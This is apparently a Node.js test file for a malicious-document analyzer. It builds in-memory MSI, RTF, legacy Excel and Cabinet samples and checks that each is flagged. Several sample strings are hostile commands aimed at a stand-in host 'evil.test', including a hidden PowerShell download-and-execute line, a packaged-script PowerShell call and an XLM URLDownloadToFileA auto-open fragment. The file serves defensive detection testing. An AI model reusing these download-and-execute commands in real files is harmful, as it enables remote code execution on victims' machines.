/* Tests for analyze_docs.js: MSI custom actions, RTF embedded objects, legacy Excel 4.0 macro sheets, Cabinet listings.
   Run from the site folder:  node tests/analyze_docs.test.js   Samples are built in memory from harmless text. */
const path = require("path"), fs = require("fs"), R = path.join(__dirname, "..");
const A = require(path.join(R, "analyze_engine.js")); require(path.join(R, "analyze_extra.js"));
const cfg = JSON.parse(fs.readFileSync(path.join(R, "analyze_rules.json"), "utf8"));
let n = 0, fails = 0; function ok(name, cond, extra) { n++; if (!cond) { fails++; console.log("FAIL", name, extra === undefined ? "" : (typeof extra === "string" ? extra : JSON.stringify(extra)).slice(0, 300)); } }
const te = s => new TextEncoder().encode(s), ids = r => r.findings.map(f => f.id);
const u16 = v => [v & 255, (v >> 8) & 255], u32 = v => [v & 255, (v >>> 8) & 255, (v >>> 16) & 255, (v >>> 24) & 255];
function cat(...p) { let t = 0; p.forEach(x => t += x.length); const o = new Uint8Array(t); let q = 0; p.forEach(x => { o.set(x, q); q += x.length; }); return o; }
function cfb(streams) {
  const SS = 512, ents = [{ name: "Root Entry", type: 5, data: new Uint8Array(0) }].concat(streams.map(s => ({ name: s.name, type: 2, data: s.data })));
  const dirSecs = Math.ceil(ents.length / 4), dataSecs = ents.map(e => e.type === 2 ? Math.ceil(Math.max(e.data.length, 4096) / SS) : 0), nSec = 1 + dirSecs + dataSecs.reduce((a, b) => a + b, 0);
  const fat = new Uint32Array(128).fill(0xffffffff); fat[0] = 0xfffffffd; for (let i = 0; i < dirSecs; i++) fat[1 + i] = i === dirSecs - 1 ? 0xfffffffe : 2 + i;
  let next = 1 + dirSecs; const starts = ents.map((e, i) => { if (e.type !== 2) return 0xfffffffe; const s = next, c = dataSecs[i]; for (let k = 0; k < c; k++) fat[s + k] = k === c - 1 ? 0xfffffffe : s + k + 1; next += c; return s; });
  const out = new Uint8Array(512 + nSec * SS), hd = out; hd.set([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1], 0); hd.set(u16(0x3e), 24); hd.set(u16(3), 26); hd.set(u16(0xfffe), 28); hd.set(u16(9), 30); hd.set(u16(6), 32);
  hd.set(u32(1), 44); hd.set(u32(1), 48); hd.set(u32(0), 56); hd.set(u32(0xfffffffe), 60); hd.set(u32(0xfffffffe), 68); hd.fill(0xff, 76, 512); hd.set(u32(0), 76);
  out.set(new Uint8Array(fat.buffer), 512);
  ents.forEach((e, i) => { const o = 512 + (1 + Math.floor(i / 4)) * SS + (i % 4) * 128; for (let k = 0; k < e.name.length; k++) out.set(u16(e.name.charCodeAt(k)), o + k * 2); out.set(u16((e.name.length + 1) * 2), o + 64); out[o + 66] = e.type; out[o + 67] = 1; out.set(u32(0xffffffff), o + 68); out.set(u32(i === 0 ? (ents.length > 1 ? 1 : 0xffffffff) : 0xffffffff), o + 76); out.set(u32(i > 0 && i < ents.length - 1 ? i + 1 : 0xffffffff), o + 72); out.set(u32(starts[i]), o + 116); out.set(u32(e.data.length), o + 120); });
  ents.forEach((e, i) => { if (e.type === 2) out.set(e.data, 512 + (starts[i]) * SS); }); return out;
}
const ALPH = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz._", enc = nm => { let o = "\u4840"; for (let i = 0; i < nm.length; i += 2) { const a = ALPH.indexOf(nm[i]), b = i + 1 < nm.length ? ALPH.indexOf(nm[i + 1]) : -1; o += b >= 0 ? String.fromCharCode(0x3800 + (b << 6) + a) : String.fromCharCode(0x4800 + a); } return o; };
(async () => {
  /* ---------- MSI custom actions ---------- */
  const strs = ["CA_Cmd", "cmd.exe", "/c powershell -w hidden -c IEX(New-Object Net.WebClient).DownloadString('http://evil.test/p.ps1')", "CA_Vbs", "Set s=CreateObject(\"WScript.Shell\"): s.Run \"cmd /c calc\"", "ProductName"];
  const poolHdr = [...u32(1252)], pool = [], data = [];
  strs.forEach(s => { const b = te(s); pool.push(...u16(b.length), ...u16(1)); data.push(...b); });
  function table(rows, ext) {
    const cols = [rows.map(r => r.a), rows.map(r => r.t + 0x8000), rows.map(r => r.s), rows.map(r => r.g)];
    const o = []; cols.forEach(c => c.forEach(v => o.push(...u16(v)))); if (ext) rows.forEach(() => o.push(...u32(0x80000000))); return new Uint8Array(o);
  }
  const rows = [{ a: 1, t: 18, s: 2, g: 3 }, { a: 4, t: 38 | 0x800, s: 0, g: 5 }];
  let r;
  for (const ext of [true, false]) {
    const msi = cfb([{ name: enc("_StringPool"), data: new Uint8Array([...poolHdr, ...pool]) }, { name: enc("_StringData"), data: new Uint8Array(data) }, { name: enc("CustomAction"), data: table(rows, ext) }]);
    r = await A.analyzeBytes(msi, { cfg, name: "setup.msi" });
    const tag = ext ? " (with ExtendedType column)" : " (without ExtendedType column)";
    ok("msi custom actions parsed" + tag, r.details.msi && r.details.msi.customActionCount === 2, r.details.msi);
    ok("msi interpreter action found" + tag, ids(r).indexOf("msi_ca_interpreter") > -1 && r.findings.find(f => f.id === "msi_ca_interpreter").sev === "high", ids(r));
    ok("msi script action found" + tag, ids(r).indexOf("msi_ca_script") > -1, ids(r));
    ok("msi action text is rule-scanned" + tag, r.findings.some(f => f.via && /MSI custom action/.test(f.via)), r.findings.map(f => f.id + ":" + f.via));
    ok("msi SYSTEM note" + tag, r.notes.some(x => /without user impersonation/.test(x)), r.notes);
    ok("msi url becomes an indicator" + tag, JSON.stringify(r.iocs).indexOf("evil.test") > -1);
  }
  const quiet = cfb([{ name: enc("_StringPool"), data: new Uint8Array([...poolHdr, ...u16(5), ...u16(1), ...u16(8), ...u16(1)]) }, { name: enc("_StringData"), data: te("SetupProduct1") }, { name: enc("CustomAction"), data: table([{ a: 1, t: 51, s: 2, g: 2 }], true) }]);
  r = await A.analyzeBytes(quiet, { cfg, name: "ok.msi" });
  ok("msi with only set-property actions raises no script finding", ids(r).indexOf("msi_ca_script") < 0 && ids(r).indexOf("msi_ca_interpreter") < 0, ids(r));
  const junk = cfb([{ name: enc("_StringPool"), data: te("short") }, { name: enc("CustomAction"), data: te("not a table at all, odd length!") }]);
  r = await A.analyzeBytes(junk, { cfg, name: "bad.msi" }); ok("damaged msi tables do not crash", !!r.verdict);

  /* ---------- RTF objects ---------- */
  const hex = b => Array.from(b).map(x => (x < 16 ? "0" : "") + x.toString(16)).join("");
  const mz = new Uint8Array(200); mz[0] = 0x4d; mz[1] = 0x5a; mz[60] = 64; mz.set(te("PE\0\0"), 64);
  const rtfPe = te("{\\rtf1{\\object\\objemb{\\*\\objdata " + hex(cat(te("\x01\x05\x00\x00OLE1"), mz)).replace(/(.{40})/g, "$1\r\n") + "}}}");
  r = await A.analyzeBytes(rtfPe, { cfg, name: "inv.rtf" });
  ok("rtf embedded program found", ids(r).indexOf("rtf_embedded_pe") > -1, ids(r));
  const eqCls = new Uint8Array([0x02, 0xce, 0x02, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0, 0, 0x46]);
  r = await A.analyzeBytes(te("{\\rtf1{\\object{\\*\\objdata " + hex(cat(new Uint8Array(40), eqCls, te("Equation.3"))) + "}}}"), { cfg, name: "e.rtf" });
  ok("rtf equation object found", ids(r).indexOf("rtf_equation_object") > -1, ids(r));
  r = await A.analyzeBytes(te("{\\rtf1{\\object{\\*\\objdata " + hex(cat(new Uint8Array(30), te("\x01Ole10Native C:\\Users\\x\\payload.js powershell -w hidden http://evil.test/a"))) + "}}}"), { cfg, name: "p.rtf" });
  ok("rtf packaged script found", ids(r).indexOf("rtf_package_object") > -1 && r.findings.find(f => f.id === "rtf_package_object").sev === "high", ids(r));
  r = await A.analyzeBytes(te("{\\rtf1\\ansi Hello {\\b world}.}"), { cfg, name: "plain.rtf" });
  ok("plain rtf is clean", !ids(r).some(i => /^rtf_/.test(i)) && r.verdict.score === 0, [ids(r), r.verdict]);

  /* ---------- legacy Excel macro sheets ---------- */
  function rec(t, d) { return [...u16(t), ...u16(d.length), ...d]; }
  function bound(name, state, type) { const nb = [...te(name)]; return rec(0x0085, [...u32(0), state, type, nb.length, 0, ...nb]); }
  const wbOf = list => new Uint8Array([...rec(0x0809, new Array(16).fill(0)), ...list.flat(), ...rec(0x000a, [])]);
  const wbPad = b => { const o = new Uint8Array(Math.max(4200, b.length)); o.set(b); return o; };
  const xlsHidden = cfb([{ name: "Workbook", data: wbPad(cat(wbOf([bound("Sheet1", 0, 0), bound("Macro1", 2, 1)]), te("Auto_Open EXEC( URLDownloadToFileA"))) }]);
  r = await A.analyzeBytes(xlsHidden, { cfg, name: "q.xls" });
  const xf = r.findings.find(f => f.id === "xls_xlm_macro");
  ok("hidden XLM sheet found and high", xf && xf.sev === "high" && /Hidden/.test(xf.title), ids(r));
  ok("excel sheets listed", r.details.excel && r.details.excel.sheets.length === 2, r.details.excel);
  const xlsPlain = cfb([{ name: "Workbook", data: wbPad(wbOf([bound("Sheet1", 0, 0), bound("Data", 0, 0)])) }]);
  r = await A.analyzeBytes(xlsPlain, { cfg, name: "plain.xls" }); ok("ordinary workbook has no macro finding", ids(r).indexOf("xls_xlm_macro") < 0, ids(r));

  /* ---------- Cabinet listing ---------- */
  function cab(names) {
    const files = names.map(nm => cat(new Uint8Array([...u32(10), ...u32(0), ...u16(0), ...u16(0), ...u16(0), ...u16(0)]), te(nm + "\0")));
    const body = cat(...files), off = 36, h = new Uint8Array(36); h.set(te("MSCF"), 0); h.set(u32(off + body.length), 8); h.set(u32(off), 16); h[24] = 3; h[25] = 1; h.set(u16(1), 26); h.set(u16(names.length), 28);
    return cat(h, body);
  }
  r = await A.analyzeBytes(cab(["readme.txt", "invoice.pdf.exe"]), { cfg, name: "u.cab" });
  ok("cab lists files", r.details.cab && r.details.cab.listed.length === 2, r.details.cab);
  ok("cab double extension found", ids(r).indexOf("cab_double_ext") > -1, ids(r));
  r = await A.analyzeBytes(cab(["setup.inf", "drv.dll"]), { cfg, name: "d.cab" });
  ok("cab with inf and dll gets a note", r.notes.some(x => /\.inf file with a program/.test(x)) && ids(r).indexOf("cab_program") > -1, [ids(r), r.notes]);
  r = await A.analyzeBytes(cab(["a.txt", "b.png"]), { cfg, name: "ok.cab" });
  ok("clean cab has no finding", !ids(r).some(i => /^cab_/.test(i)), ids(r));
  console.log(n + " checks, " + fails + " failure(s)"); console.log(fails ? "FAIL" : "PASS"); process.exit(fails ? 1 : 0);
})();
